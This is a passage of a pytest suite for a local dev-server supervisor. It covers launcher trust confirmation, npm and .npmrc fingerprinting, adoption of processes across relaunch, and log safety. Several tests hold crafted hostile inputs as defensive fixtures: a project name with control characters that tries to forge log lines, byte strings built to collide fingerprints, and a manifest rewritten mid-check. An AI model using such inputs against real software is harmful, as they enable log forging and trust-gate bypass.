) -> None:
    """The upkeep rotates the logs of rows it saw running. On a mount that had gone
    it never came back, and no project's state was read again. A Start, a custom
    command and the output panel ask on the window's own thread.

    Dies on a resolve with no limit in any of them."""
    project = Path(dead_mount.path) / "site"

    assert supervisor.rotate_log_at(project, "site") is False
    assert supervisor.log_path_for(project, "site").parent == supervisor.log_dir
    for start in (
        lambda: supervisor.start(project, "site", ("./start.sh",), 5005),
        lambda: supervisor.compose_up(project, "site", UP, None, lambda _end: None),
        lambda: supervisor.run_action(
            project, "site", "Build", ("make",), None, timeout=1, on_done=lambda _: None
        ),
    ):
        with pytest.raises(OSError) as caught:
            start()
        assert why(caught.value) == "its folder did not answer in time"
    assert dead_mount.held == []
    assert supervisor.running() == frozenset()


def test_rotating_by_path_leaves_a_missing_log_alone(supervisor, project) -> None:
    """A row that never had a log here must cost one failed open, not a file."""
    assert supervisor.rotate_log_at(project, "demo") is False
    assert not supervisor.log_path_for(project, "demo").exists()


def test_npm_material_cannot_be_forged_by_moving_bytes_between_its_parts(
    tmp_path: Path,
) -> None:
    """LWSM-1363. The parts are joined by marker text that a JSON string and a
    `.npmrc` can both contain. Unframed, a `postdev` ending in the `.npmrc`
    marker plus no `.npmrc`, and a shorter `postdev` plus an `.npmrc` ending
    in the no-`.npmrc` marker, hashed identically — so a confirmation of one
    covered the other.
    """
    argv = ("npm", "run", "dev")
    first = tmp_path / "first"
    second = tmp_path / "second"
    for directory, post in ((first, "c\0npmrc\0X"), (second, "c")):
        directory.mkdir()
        (directory / "package.json").write_text(
            json.dumps({"scripts": {"dev": "vite", "postdev": post}}),
            encoding="utf-8",
        )
    (second / ".npmrc").write_bytes(b"X\0no-npmrc\0")

    assert launcher_fingerprint(first, argv) != launcher_fingerprint(second, argv)


def test_npm_run_refuses_an_npmrc_others_can_rewrite(supervisor, project: Path) -> None:
    """LWSM-1363. `.npmrc` changes what `npm run` executes, so it meets the
    refusals `package.json` does in that role: a file another account can
    rewrite is refused before the trust gate, not after it.
    """
    (project / "package.json").write_text(
        json.dumps({"scripts": {"dev": "sleep 30"}}), encoding="utf-8"
    )
    npmrc = project / ".npmrc"
    npmrc.write_text("fund=false\n", encoding="utf-8")
    npmrc.chmod(0o666)
    argv = ["npm", "run", "dev"]

    with pytest.raises(LauncherRefused, match="group- or other-writable"):
        supervisor.start(project, name="demo", argv=argv, port=None)


def test_the_npm_trust_refusal_carries_what_npm_will_run(
    supervisor, project: Path
) -> None:
    """LWSM-1365. The dialog for `npm run dev` showed "npm" and its arguments,
    and never the strings `/bin/sh` will run or the `.npmrc` that shapes them:
    the material the fingerprint is bound to. ADR-0003: "not security theatre
    only if it shows what will actually run". Unrelated scripts stay out.
    """
    (project / "package.json").write_text(
        json.dumps({"scripts": {"predev": "a", "dev": "b", "build": "c"}}),
        encoding="utf-8",
    )
    (project / ".npmrc").write_text(
        "fund=false\nscript-shell=./x.sh\n", encoding="utf-8"
    )

    with pytest.raises(LauncherUntrusted) as caught:
        supervisor.start(project, name="demo", argv=["npm", "run", "dev"], port=None)

    assert caught.value.npm_shown == (
        ("predev", "a"),
        ("dev", "b"),
        (".npmrc", "fund=false"),
        (".npmrc", "script-shell=./x.sh"),
    )


def test_the_npm_trust_refusal_fingerprints_exactly_what_it_shows(
    supervisor, project: Path, monkeypatch
) -> None:
    """LWSM-1604. The fingerprint and the dialog's text came from separate
    reads of `package.json`, so a rewrite between them had the user confirm a
    script they were never shown. Here every read flips the file between two
    scripts; the fingerprint must still be that of the text the refusal shows.
    """
    from lwsm import trust as trust_module

    manifest = project / "package.json"
    scripts = ({"dev": "harmless"}, {"dev": "hostile"})
    manifest.write_text(json.dumps({"scripts": scripts[0]}), encoding="utf-8")
    reads = []
    real = trust_module._resolved_bytes

    def flipping(path: Path) -> bytes | None:
        data = real(path)
        if path.name == "package.json":
            reads.append(data)
            flip = scripts[len(reads) % 2]
            manifest.write_text(json.dumps({"scripts": flip}), encoding="utf-8")
        return data

    monkeypatch.setattr(trust_module, "_resolved_bytes", flipping)
    argv = ("npm", "run", "dev")

    with pytest.raises(LauncherUntrusted) as caught:
        supervisor.start(project, name="demo", argv=list(argv), port=None)

    monkeypatch.setattr(trust_module, "_resolved_bytes", real)
    shown = dict(caught.value.npm_shown)["dev"]
    manifest.write_text(json.dumps({"scripts": {"dev": shown}}), encoding="utf-8")
    assert caught.value.fingerprint == launcher_fingerprint(project, argv)


# --------------------------------------------------------------------------
# LWSM-1428: the servers this manager started, across a relaunch
# --------------------------------------------------------------------------


def started_session(tmp_path: Path, record: Path) -> Supervisor:
    """One app session: its own supervisor, sharing `record` with the next."""
    return Supervisor(
        probe=FakeProbe(), log_dir=tmp_path / "logs", started=StartedStore(record)
    )


def stored(record: Path) -> list[dict]:
    return json.loads(record.read_text("utf-8"))["started"]


def start_sleeper(sup: Supervisor, project: Path) -> ManagedProcess:
    """A launcher that stays up as its group's leader, with a grandchild."""
    write_launcher(project, "sleep 30 &\ntouch ready\nwait\n")
    argv = ("./start.sh",)
    sup.trust.confirm(project, launcher_fingerprint(project, argv))
    managed = sup.start(project, name="demo", argv=list(argv), port=None)
    await_ready(project)
    return managed


def await_older_than_a_tick(proc: psutil.Process) -> None:
    """Block until `proc` started more than a start-time tick ago.

    An adopted group is vouched for only by a member that started at least
    `START_TIME_RESOLUTION_SECONDS` before the last check (`_vouched`,
    LWSM-1494), so a server adopted within a tick of its start reads as gone.
    A relaunch never comes that fast; a fast CI runner did, and failed these
    tests on GitHub while they passed here.
    """
    margin = 2 * supervisor_module.START_TIME_RESOLUTION_SECONDS
    assert wait_until(
        lambda: (
            supervisor_module._boot_clock()
            - supervisor_module._started_since_boot(proc)
            > margin
        )
    ), "the process never aged past one start-time tick"


def test_a_start_is_recorded_and_a_stop_forgets_it(
    tmp_path: Path, project: Path
) -> None:
    """INV-1 and INV-2: the launcher's PID and `create_time` go in on start,
    and the entry comes out on stop."""
    record = tmp_path / "state" / "started.json"
    sup = started_session(tmp_path, record)
    try:
        managed = start_sleeper(sup, project)

        (entry,) = stored(record)
        assert entry["project"] == str(project.resolve())
        assert entry["pid"] == managed.pid
        assert entry["create_time"] == psutil.Process(managed.pid).create_time()

        sup.stop(project, grace=0.5)
        assert stored(record) == []
    finally:
        end_session(sup)


def test_a_start_whose_boot_time_cannot_be_read_still_succeeds(
    tmp_path: Path, project: Path, monkeypatch
) -> None:
    """LWSM-1524: `psutil.boot_time()` raises RuntimeError when /proc/stat has
    no `btime` line. `_record` caught only `psutil.Error`, so `start()` raised
    after the entry was registered: a failed Start for a live server."""
    record = tmp_path / "state" / "started.json"
    sup = started_session(tmp_path, record)

    def no_btime() -> float:
        raise RuntimeError("line 'btime' not found in /proc/stat")

    monkeypatch.setattr(psutil, "boot_time", no_btime)
    try:
        managed = start_sleeper(sup, project)
        assert sup.running()
        assert managed.pid > 0
        # Still adoptable by `create_time`, as an entry from before LWSM-1448.
        (entry,) = stored(record)
        assert entry["pid"] == managed.pid
        assert "since_boot" not in entry
    finally:
        end_session(sup)


def test_an_adoption_whose_boot_time_cannot_be_read_is_refused_not_raised(
    tmp_path: Path, project: Path, monkeypatch, caplog
) -> None:
    """LWSM-1640 (review 05.5): `_adoptable` let the RuntimeError `_record` handles
    out, and every entry after this one was lost with it."""
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    managed = start_sleeper(first, project)
    first.close()

    def no_btime() -> float:
        raise RuntimeError("line 'btime' not found in /proc/stat")

    second = started_session(tmp_path, record)
    try:
        with monkeypatch.context() as broken:
            broken.setattr(psutil, "boot_time", no_btime)
            assert second.adopt() == frozenset()
        assert "its start time cannot be compared" in caplog.text
        assert [entry.project for entry in second.not_adopted] == [project.resolve()]
    finally:
        second.close()
        os.killpg(managed.pid, signal.SIGKILL)
        _reap(managed.popen)


@pytest.mark.parametrize("error", [RuntimeError("no btime"), OSError(5, "I/O error")])
def test_a_group_nobody_can_vouch_for_is_ended_not_raised(
    supervisor: Supervisor, monkeypatch, error
) -> None:
    """The same read, for a group whose adopted leader has gone."""

    def fail(_proc) -> float:
        raise error

    monkeypatch.setattr(supervisor_module, "_started_since_boot", fail)
    managed = SimpleNamespace(handle=object(), vouched_at=100.0)

    assert supervisor._vouched(managed, [object()], 200.0) is False


def test_a_stop_after_quit_began_leaves_a_relaunch_s_record_alone(
    tmp_path: Path, project: Path
) -> None:
    """LWSM-1447: a quitting copy releases the single-instance socket before
    its queued stops run, so a relaunch can record a server in between.

    `_save` writes the store's whole view, and the quitting copy's view never
    saw the relaunch's entry, so its stop wiped it. Once the record is frozen
    the stop leaves the file alone; the stopped server's own entry stays
    behind, and the next adoption refuses it as gone (INV-3).
    """
    record = tmp_path / "state" / "started.json"
    quitting = started_session(tmp_path, record)
    try:
        start_sleeper(quitting, project)
        quitting.freeze_started_record()

        relaunch = StartedStore(record)
        relaunch.add(StartedEntry(tmp_path / "other", "other", 4242, 1.5, 3001))

        quitting.stop(project, grace=0.5)
        assert 4242 in [entry["pid"] for entry in stored(record)], (
            "the quitting copy's stop wiped the relaunch's server"
        )
        assert quitting.started.entries() == [], (
            "the frozen store stopped tracking its own entries"
        )
    finally:
        end_session(quitting)


def test_a_stop_still_queued_at_quit_is_not_left_for_a_relaunch(
    tmp_path: Path, project: Path, monkeypatch
) -> None:
    """LWSM-1508: a stop queued behind the four stop workers had not removed
    its entry when the quit froze the record, so the file kept it.

    A relaunch then adopted a server the quitting copy was about to kill, and
    showed it failed and "stopped on its own" when it died. The freeze now
    writes the record without the queued stops' entries first.
    """
    record = tmp_path / "state" / "started.json"
    quitting = started_session(tmp_path, record)
    release = threading.Event()
    real_stop = quitting.stop

    def held_stop(*args, **kwargs):
        # Stands in for a stop waiting for a free worker.
        release.wait(timeout=30)
        return real_stop(*args, **kwargs)

    monkeypatch.setattr(quitting, "stop", held_stop)
    try:
        start_sleeper(quitting, project)
        future = quitting.stop_async(project, grace=0.5)
        quitting.freeze_started_record()

        assert StartedStore(record).entries() == [], (
            "a relaunch would adopt a server whose stop is queued"
        )
        release.set()
        future.result(timeout=30)
    finally:
        release.set()
        end_session(quitting)


@pytest.mark.parametrize("stop_is", ["queued", "over"])
def test_a_quit_in_a_restart_leaves_the_project_to_be_offered(
    tmp_path: Path, project: Path, monkeypatch, stop_is: str
) -> None:
    """INV-9 of LWSM-1428 (LWSM-1642): a quit during the stop half of a Restart
    left the server stopped, and the next launch was told nothing of it.

    The relaunch is handed the project to offer. It adopts nothing, even while
    the server is still up: this copy is about to stop that one.
    """
    record = tmp_path / "state" / "started.json"
    quitting = started_session(tmp_path, record)
    release = threading.Event()
    real_stop = quitting.stop

    def held_stop(*args, **kwargs):
        release.wait(timeout=30)
        return real_stop(*args, **kwargs)

    monkeypatch.setattr(quitting, "stop", held_stop)
    try:
        start_sleeper(quitting, project)
        fields = set(stored(record)[0]) - {"since_boot", "boot_id"}
        future = quitting.stop_async(project, grace=0.5)
        if stop_is == "over":
            release.set()
            future.result(timeout=30)
            assert stored(record) == [], "the stop half clears the record as before"
        quitting.freeze_started_record([(project, "demo", 3001)])

        assert [set(entry) for entry in stored(record)] == [fields]
        relaunch = started_session(tmp_path, record)
        assert relaunch.adopt() == frozenset()
        assert [entry.project for entry in relaunch.not_adopted] == [project]
        assert stored(record) == [], "offered once, not at every launch"
        relaunch.close()
        release.set()
        future.result(timeout=30)
    finally:
        release.set()
        end_session(quitting)


def test_a_group_that_ended_on_its_own_is_forgotten(
    tmp_path: Path, project: Path
) -> None:
    """INV-2: `reap_exited` drops the entry with the slot, or the next launch
    would try to adopt a server that is long gone."""
    record = tmp_path / "started.json"
    sup = started_session(tmp_path, record)
    try:
        write_launcher(project, "exit 3\n")
        argv = ("./start.sh",)
        sup.trust.confirm(project, launcher_fingerprint(project, argv))
        sup.start(project, name="demo", argv=list(argv), port=None)
        assert wait_until(lambda: sup.exited(project))

        sup.reap_exited()

        assert stored(record) == []
    finally:
        sup.close()


def test_adoption_takes_only_the_same_process(tmp_path: Path, project: Path) -> None:
    """INV-3: PID, `create_time` and group must all still match.

    A changed `create_time` is a reused PID; a process in someone else's group
    is not the leader we started; a PID with no process is a server gone.
    """
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    managed = start_sleeper(first, project)
    first.close()
    stranger = subprocess.Popen(["sleep", "30"])  # in the test's own group
    gone = subprocess.Popen(["true"])
    gone.wait()
    try:
        created = psutil.Process(stranger.pid).create_time()
        for path, pid, when in [
            (Path("/srv/reused"), managed.pid, 1.0),
            (Path("/srv/stranger"), stranger.pid, created),
            (Path("/srv/gone"), gone.pid, 1.0),
        ]:
            first.started.add(StartedEntry(path, "x", pid, when, None))

        second = started_session(tmp_path, record)
        try:
            assert second.adopt() == {project.resolve()}
            assert second.running() == {project.resolve()}
            assert [e["project"] for e in stored(record)] == [str(project.resolve())]
        finally:
            second.stop(project, grace=0.5)
            second.close()
    finally:
        stranger.kill()
        stranger.wait()
        _reap(managed.popen)


def test_a_clock_step_between_sessions_still_adopts(
    tmp_path: Path, project: Path, monkeypatch
) -> None:
    """LWSM-1448, INV-8: psutil's `create_time` adds `/proc/stat`'s boot time,
    which moves when the wall clock is stepped, so a clock correction between
    two sessions read our own server as a reused PID and showed it foreign.

    The step is simulated where psutil reads the boot time: two minutes on.
    """
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    managed = start_sleeper(first, project)
    first.close()
    real_boot_time = psutil._pslinux.boot_time
    monkeypatch.setattr(psutil._pslinux, "boot_time", lambda: real_boot_time() + 120)
    second = started_session(tmp_path, record)
    try:
        assert second.adopt() == {project.resolve()}
    finally:
        second.stop(project, grace=0.5)
        second.close()
        _reap(managed.popen)


def test_a_clock_step_after_adoption_still_stops_a_one_process_server(
    tmp_path: Path, project: Path, monkeypatch
) -> None:
    """LWSM-1513: psutil caches `create_time` on the adopted leader's handle,
    while `_started_since_boot` takes away a fresh boot time. A backward step
    longer than the server's uptime then made the leader read as newer than
    the last vouch, so a one-process group had no member to vouch for it, and
    Stop signalled nothing and reported success.

    The leader passing `_alive` vouches by itself: psutil's identity check is
    on the boot clock, and while it lives its PID, the group id, is not free.
    """
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    write_launcher(project, "touch ready\nexec sleep 30\n")
    argv = ("./start.sh",)
    first.trust.confirm(project, launcher_fingerprint(project, argv))
    managed = first.start(project, name="demo", argv=list(argv), port=None)
    await_ready(project)
    first.close()
    second = started_session(tmp_path, record)
    try:
        assert second.adopt() == {project.resolve()}
        real_boot_time = psutil._pslinux.boot_time
        monkeypatch.setattr(
            psutil._pslinux, "boot_time", lambda: real_boot_time() - 120
        )

        second.stop(project, grace=0.5)

        assert wait_until(lambda: managed.popen.poll() is not None), (
            "Stop reported success and left the adopted server running"
        )
    finally:
        second.close()
        _reap(managed.popen)


def test_an_entry_from_another_boot_is_not_adopted(
    tmp_path: Path, project: Path, monkeypatch, caplog
) -> None:
    """LWSM-1448, INV-8: after a reboot no stored PID is the one started, even
    where a new process has the same PID and start since boot."""
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    managed = start_sleeper(first, project)
    first.close()
    try:
        monkeypatch.setattr(supervisor_module, "_boot_id", lambda: "another-boot")
        second = started_session(tmp_path, record)
        with caplog.at_level("INFO", logger="lwsm.supervisor"):
            assert second.adopt() == frozenset()
        assert "restarted" in caplog.text
        second.close()
    finally:
        _reap(managed.popen)


def test_adoption_keeps_what_it_could_not_take_back(
    tmp_path: Path, project: Path
) -> None:
    """LWSM-1035: an entry whose server is gone is kept on `not_adopted`, for
    the restore offer; one taken back is not. Before adoption runs, empty."""
    record = tmp_path / "started.json"
    other = tmp_path / "other-project"
    other.mkdir()
    first = started_session(tmp_path, record)
    alive = start_sleeper(first, project)
    gone = start_sleeper(first, other)
    first.close()
    _reap(gone.popen)
    try:
        second = started_session(tmp_path, record)
        assert second.not_adopted == ()
        assert second.adopt() == frozenset({project})
        assert [entry.project for entry in second.not_adopted] == [other]
        assert [Path(entry["project"]) for entry in stored(record)] == [project]
        second.close()
    finally:
        _reap(alive.popen)


@pytest.mark.parametrize(
    "text",
    [
        "not json",
        '{"schema_version": 2, "started": [{"project": "/srv/a", "name": "a",'
        ' "pid": 4242, "create_time": 1.0, "port": null}]}',
        '{"schema_version": 1}',
        '{"schema_version": 1, "started": [{"project": "rel", "name": "a",'
        ' "pid": 4242, "create_time": 1.0, "port": null}]}',
        '{"schema_version": 1, "started": [{"project": "/srv/a", "name": "a",'
        ' "pid": true, "create_time": 1.0, "port": null}]}',
        '{"schema_version": 1, "started": [{"project": "/srv/a", "name": "a",'
        ' "pid": 4242, "create_time": "now", "port": null}]}',
        '{"schema_version": 1, "started": ["junk"]}',
        '{"schema_version": 1, "started": [{"project": "/srv/a", "name": "a",'
        ' "pid": 4242, "create_time": 1.0, "port": null, "since_boot": 1.0}]}',
    ],
    ids=[
        "not json",
        "newer schema",
        "no list",
        "relative",
        "bool pid",
        "text time",
        "not an object",
        "half the boot identity",
    ],
)
def test_a_bad_record_adopts_nothing(tmp_path: Path, text: str) -> None:
    """INV-4: a record that cannot be trusted is no reason the app fails to
    open; those servers read `running (foreign)`, as before LWSM-1428."""
    record = tmp_path / "started.json"
    record.write_text(text, "utf-8")

    sup = started_session(tmp_path, record)
    try:
        # Asked of the reader: `adopt` refuses a made-up PID whatever was read.
        assert sup.started.entries() == []
        assert sup.adopt() == frozenset()
        assert not sup.running()
    finally:
        sup.close()


def test_a_refused_started_record_is_logged_with_its_reason(
    tmp_path: Path, caplog
) -> None:
    """LWSM-1492: the started record shares `TrustStore`'s reader but keeps
    its own handling, a log line rather than a reason for the window."""
    record = tmp_path / "started.json"
    record.write_text('{"schema_version": 2, "started": []}', "utf-8")

    with caplog.at_level("WARNING", logger=stores_module.log.name):
        assert StartedStore(record).entries() == []

    assert "schema_version 2 is not 1; adopting nothing" in caplog.text
    assert str(record) in caplog.text


def test_an_adopted_server_is_owned_and_stops(tmp_path: Path, project: Path) -> None:
    """INV-5 and INV-6: after a relaunch the group is ours again, so the
    controller reads it as `running` with Restart, and Stop signals the whole
    group with no `Popen` to wait on."""
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    managed = start_sleeper(first, project)
    first.close()
    second = started_session(tmp_path, record)
    try:
        grandchild = child_running(managed.pid, "sleep", "30")
        await_older_than_a_tick(grandchild)
        second.adopt()
        assert second.owns_pid(project, grandchild.pid), "the server is not ours"

        outcome = second.stop(project, grace=0.5)

        assert grandchild.pid in outcome.terminated
        assert wait_until(lambda: not _alive(grandchild.pid))
        assert outcome.exit_code is None, "an adopted leader cannot be waited on"
        assert not second.running()
        assert stored(record) == []
    finally:
        second.close()
        _reap(managed.popen)


def test_a_record_that_repeats_a_key_adopts_nothing(
    tmp_path: Path, project: Path
) -> None:
    """LWSM-1436: the reader kept the last of two values and said nothing, so
    a hand edit decided which process was adopted as ours. The last value here
    names a live server that would pass every adoption check."""
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    managed = start_sleeper(first, project)
    first.close()
    (entry,) = stored(record)
    record.write_text(
        '{"schema_version": 1, "started": [{'
        f'"project": {json.dumps(entry["project"])}, "name": "demo", '
        f'"pid": 4242, "pid": {entry["pid"]}, '
        f'"create_time": {entry["create_time"]!r}, "port": null}}]}}',
        "utf-8",
    )
    second = started_session(tmp_path, record)
    try:
        assert second.adopt() == frozenset()
        assert not second.running()
    finally:
        second.close()
        _reap(managed.popen)


def test_a_record_that_repeats_a_project_adopts_nothing(
    tmp_path: Path, project: Path
) -> None:
    """LWSM-1524: two entries for one project were kept last-wins, so a hand
    edit decided which PID was ours — the ambiguity LWSM-1436 refuses for a
    repeated key. The last entry here names a live server that would pass
    every adoption check."""
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    managed = start_sleeper(first, project)
    first.close()
    (entry,) = stored(record)
    decoy = {**entry, "pid": 4242}
    record.write_text(
        json.dumps({"schema_version": 1, "started": [decoy, entry]}), "utf-8"
    )
    second = started_session(tmp_path, record)
    try:
        # Neither the last nor the first, whose PID `adopt` would refuse anyway.
        assert second.started.entries() == []
        assert second.adopt() == frozenset()
        assert not second.running()
    finally:
        second.close()
        _reap(managed.popen)


def test_a_refused_adoption_says_which_check_failed(tmp_path: Path, caplog) -> None:
    """LWSM-1443: a refusal logged nothing, so one caused by a clock step
    between sessions could not be told from no record at all."""
    stranger = subprocess.Popen(["sleep", "30"])  # in the test's own group
    gone = subprocess.Popen(["true"])
    gone.wait()
    record = tmp_path / "started.json"
    try:
        created = psutil.Process(stranger.pid).create_time()
        sup = started_session(tmp_path, record)
        for path, pid, when in [
            (Path("/srv/clock"), stranger.pid, created + 5.0),
            (Path("/srv/group"), stranger.pid, created),
            (Path("/srv/gone"), gone.pid, 1.0),
        ]:
            sup.started.add(StartedEntry(path, path.name, pid, when, None))
        # LWSM-1448: with `since_boot` stored, that is what must match.
        since_boot = supervisor_module._started_since_boot(psutil.Process(stranger.pid))
        sup.started.add(
            StartedEntry(
                Path("/srv/later"),
                "later",
                stranger.pid,
                created,
                None,
                since_boot + 5.0,
                supervisor_module._boot_id(),
            )
        )
        with caplog.at_level("INFO", logger="lwsm.supervisor"):
            assert sup.adopt() == frozenset()
        sup.close()
    finally:
        stranger.kill()
        stranger.wait()

    text = caplog.text
    assert "not adopting later" in text and "another time" in text
    assert "not adopting clock" in text and "create_time" in text
    assert "not adopting group" in text and "process group" in text
    assert "not adopting gone" in text and "no longer runs" in text


@pytest.mark.parametrize("reservation", ["starting", "stopping"])
def test_adoption_leaves_a_project_with_a_start_or_stop_in_flight_alone(
    tmp_path: Path, project: Path, reservation: str
) -> None:
    """LWSM-1442: `adopt()` checked only `processes`, so a start in flight
    for the same project later overwrote the adopted entry and leaked its log
    descriptor. Dies on dropping the reservation check."""
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    managed = start_sleeper(first, project)
    first.close()
    second = started_session(tmp_path, record)
    try:
        getattr(second._registry, reservation).add(project.resolve())

        assert second.adopt() == frozenset()
        assert not second.running()
    finally:
        getattr(second._registry, reservation).discard(project.resolve())
        second.close()
        _reap(managed.popen)


def test_an_adopted_group_id_reissued_after_the_group_ended_is_not_ours(
    tmp_path: Path, project: Path, monkeypatch
) -> None:
    """LWSM-1494: an adopted entry outlived its group until the next upkeep
    tick, and meanwhile ownership was judged by group id alone. Once every
    member has exited the kernel may reissue that id, and a process in the
    reissued group read as ours.

    The reissue is simulated: a stranger started after the group ended is
    reported as a member of the old group id.
    """
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    write_launcher(project, "touch ready\nwhile [ ! -e go ]; do sleep 0.02; done\n")
    argv = ("./start.sh",)
    first.trust.confirm(project, launcher_fingerprint(project, argv))
    managed = first.start(project, name="demo", argv=list(argv), port=None)
    await_ready(project)
    first.close()
    second = started_session(tmp_path, record)
    stranger = None
    try:
        assert second.adopt() == {project.resolve()}
        (project / "go").touch()
        managed.popen.wait(timeout=5)
        stranger = subprocess.Popen(["sleep", "30"])
        real_getpgid = os.getpgid

        def reissued(pid: int) -> int:
            return managed.pid if pid == stranger.pid else real_getpgid(pid)

        with monkeypatch.context() as patched:
            patched.setattr(os, "getpgid", reissued)
            assert not second.owns_pid(project, stranger.pid), "a stranger is ours"
            assert not second.group_alive(project), "a reissued group is ours"
            second.reap_exited()
            assert project.resolve() not in second.running()
            assert stranger.poll() is None, "the stranger was signalled"
    finally:
        if stranger is not None:
            stranger.kill()
            stranger.wait()
        second.close()
        _reap(managed.popen)


def test_an_adopted_server_stays_ours_after_its_launcher_exits(
    tmp_path: Path, project: Path
) -> None:
    """LWSM-1437, INV-5: an adopted leader is reaped by its new parent the
    moment it exits, so `is_running()` turns False while the server it left
    still runs in the group. `owns_pid` called that server a stranger's while
    `group_alive` and `stop()` still held it.

    The test process is the first session's parent, so `popen.wait()` here is
    the new parent reaping the leader. Dies on restoring the `is_running()`
    gate for an adopted entry.
    """
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    write_launcher(
        project,
        "sleep 30 &\ntouch ready\nwhile [ ! -e go ]; do sleep 0.02; done\n",
    )
    argv = ("./start.sh",)
    first.trust.confirm(project, launcher_fingerprint(project, argv))
    managed = first.start(project, name="demo", argv=list(argv), port=None)
    first.close()
    second = started_session(tmp_path, record)
    try:
        await_ready(project)
        # By argument, not name: the wait loop's own `sleep 0.02` is a child too.
        server = child_running(managed.pid, "sleep", "30")
        await_older_than_a_tick(server)
        assert second.adopt() == {project.resolve()}
        (project / "go").touch()
        managed.popen.wait(timeout=5)

        assert second.group_alive(project), "the fixture's server did not survive"
        assert second.owns_pid(project, server.pid), "the server is not ours"
        assert not second.owns_pid(project, managed.pid), "the leader is gone"

        outcome = second.stop(project, grace=0.5)
        assert server.pid in outcome.terminated
    finally:
        second.close()
        _reap(managed.popen)


def test_a_name_with_control_characters_cannot_forge_a_log_line(
    supervisor: Supervisor, project: Path, caplog
) -> None:
    """Row 05.6: a project name is outside text, and `app.log` is one record
    per line. The lines on its start, its stop and its own exit are cleaned."""
    hostile = "demo\nFORGED record\x1b[31m"
    write_launcher(project, "exit 0\n")
    argv = ["./start.sh"]
    supervisor.trust.confirm(project, launcher_fingerprint(project, tuple(argv)))

    with caplog.at_level("INFO", logger=supervisor_module.log.name):
        supervisor.start(project, name=hostile, argv=argv, port=None)
        supervisor.stop(project)
        supervisor.start(project, name=hostile, argv=argv, port=None)
        assert wait_until(lambda: bool(supervisor.reap_exited()))

    messages = [r.getMessage() for r in caplog.records]
    assert any("demo" in m and "exited on its own" in m for m in messages)
    for message in messages:
        assert "\n" not in message, message
        assert "\x1b" not in message, message


class _Probe:
    """A process handle whose status read raises `error`."""

    pid = 4242

    def __init__(self, error: BaseException) -> None:
        self.error = error

    def is_running(self) -> bool:
        return True

    def status(self) -> str:
        raise self.error


def test_a_bare_oserror_other_than_a_vanished_process_counts_as_alive() -> None:
    """Row 05.4: `/proc` refusing a read (EACCES under hidepid) is the
    `AccessDenied` case, not death; only ENOENT or ESRCH means gone."""
    assert supervisor_module._alive(_Probe(OSError(errno.EACCES, "denied")))
    assert not supervisor_module._alive(_Probe(OSError(errno.ENOENT, "gone")))
    assert not supervisor_module._alive(_Probe(OSError(errno.ESRCH, "gone")))


def test_reap_exited_removes_the_record_before_it_frees_the_slot(
    supervisor: Supervisor, project: Path
) -> None:
    """Row 05.2: the record goes while the slot is still held, so a start for
    the same project cannot land its fresh record in the gap and lose it."""
    write_launcher(project, "exit 0\n")
    argv = ["./start.sh"]
    supervisor.trust.confirm(project, launcher_fingerprint(project, tuple(argv)))
    seen: list[bool] = []
    real_remove = supervisor.started.remove

    def spy(*projects: Path) -> None:
        seen.append(project.resolve() in supervisor._registry.processes)
        real_remove(*projects)

    supervisor.started.remove = spy  # type: ignore[method-assign]
    supervisor.start(project, name="demo", argv=argv, port=None)
    assert wait_until(lambda: bool(supervisor.reap_exited()))
    assert seen == [True]


def test_a_start_cannot_land_while_an_exited_server_is_reaped(
    supervisor: Supervisor, project: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """LWSM-1635: the reap's last step removes the project's Open link directory. A
    Start let in after the slot was freed had made its own there, and lost it."""
    argv = ("./start.sh",)
    write_launcher(project, "exit 0\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))

    def start() -> ManagedProcess:
        return supervisor.start(project, name="demo", argv=list(argv), port=None)

    start()
    refused: list[str] = []
    real_discard = openlink.discard

    def a_start_first(which: Path) -> None:
        with pytest.raises(AlreadyRunning) as refusal:
            start()
        refused.append(str(refusal.value))
        real_discard(which)

    with monkeypatch.context() as patched:
        patched.setattr(openlink, "discard", a_start_first)
        assert wait_until(lambda: bool(supervisor.reap_exited()))
    assert len(refused) == 1

    # Let go of once it is over, and where it raised.
    start()

    def boom(_which: Path) -> None:
        raise OSError("no such directory")

    with monkeypatch.context() as patched:
        patched.setattr(openlink, "discard", boom)
        assert wait_until(lambda: supervisor.exited(project))
        with pytest.raises(OSError, match="no such directory"):
            supervisor.reap_exited()
    assert not supervisor.is_stopping(project)


def test_closing_a_descriptor_twice_is_logged_not_silent(
    tmp_path: Path, caplog
) -> None:
    """Row 05.3: an EBADF from a double close names a descriptor bug."""
    fd = os.open(tmp_path / "f", os.O_CREAT | os.O_WRONLY)
    supervisor_module._close_quietly(fd)
    with caplog.at_level("DEBUG", logger=supervisor_module.log.name):
        supervisor_module._close_quietly(fd)
    assert any(
        "EBADF" in r.getMessage() or "Bad file" in r.getMessage()
        for r in caplog.records
    )


# --------------------------------------------------------------------------
# LWSM-1587 — the Open link file
# --------------------------------------------------------------------------


def test_a_started_server_gets_its_link_file_and_a_stop_removes_it(
    supervisor: Supervisor, project: Path
) -> None:
    """The child learns the path, can write its link there, and the directory
    goes once the server has exited (ADR-0006 § The Open link file)."""
    write_launcher(
        project,
        r"""
        printf '%s' "$LWSM_OPEN_URL_FILE" > seen
        printf 'http://localhost:8611/?t=1\n' > "$LWSM_OPEN_URL_FILE"
        sleep 30 &
        touch ready
        wait
        """,
    )
    argv = ("./start.sh",)
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))
    supervisor.start(project, name="demo", argv=list(argv), port=None)
    await_ready(project)

    directory = openlink.link_dir(project)
    assert (project / "seen").read_text("utf-8") == str(directory / openlink.FILE_NAME)
    assert openlink.read_link(project, 8611) == "http://localhost:8611/?t=1"

    supervisor.stop(project, grace=0.5)
    assert not directory.exists()


def test_adoption_removes_the_link_directory_of_a_server_that_is_gone(
    tmp_path: Path, project: Path
) -> None:
    """A server that died while the app was closed leaves no stale link."""
    record = tmp_path / "started.json"
    first = started_session(tmp_path, record)
    gone = start_sleeper(first, project)
    first.close()
    directory = openlink.link_dir(project)
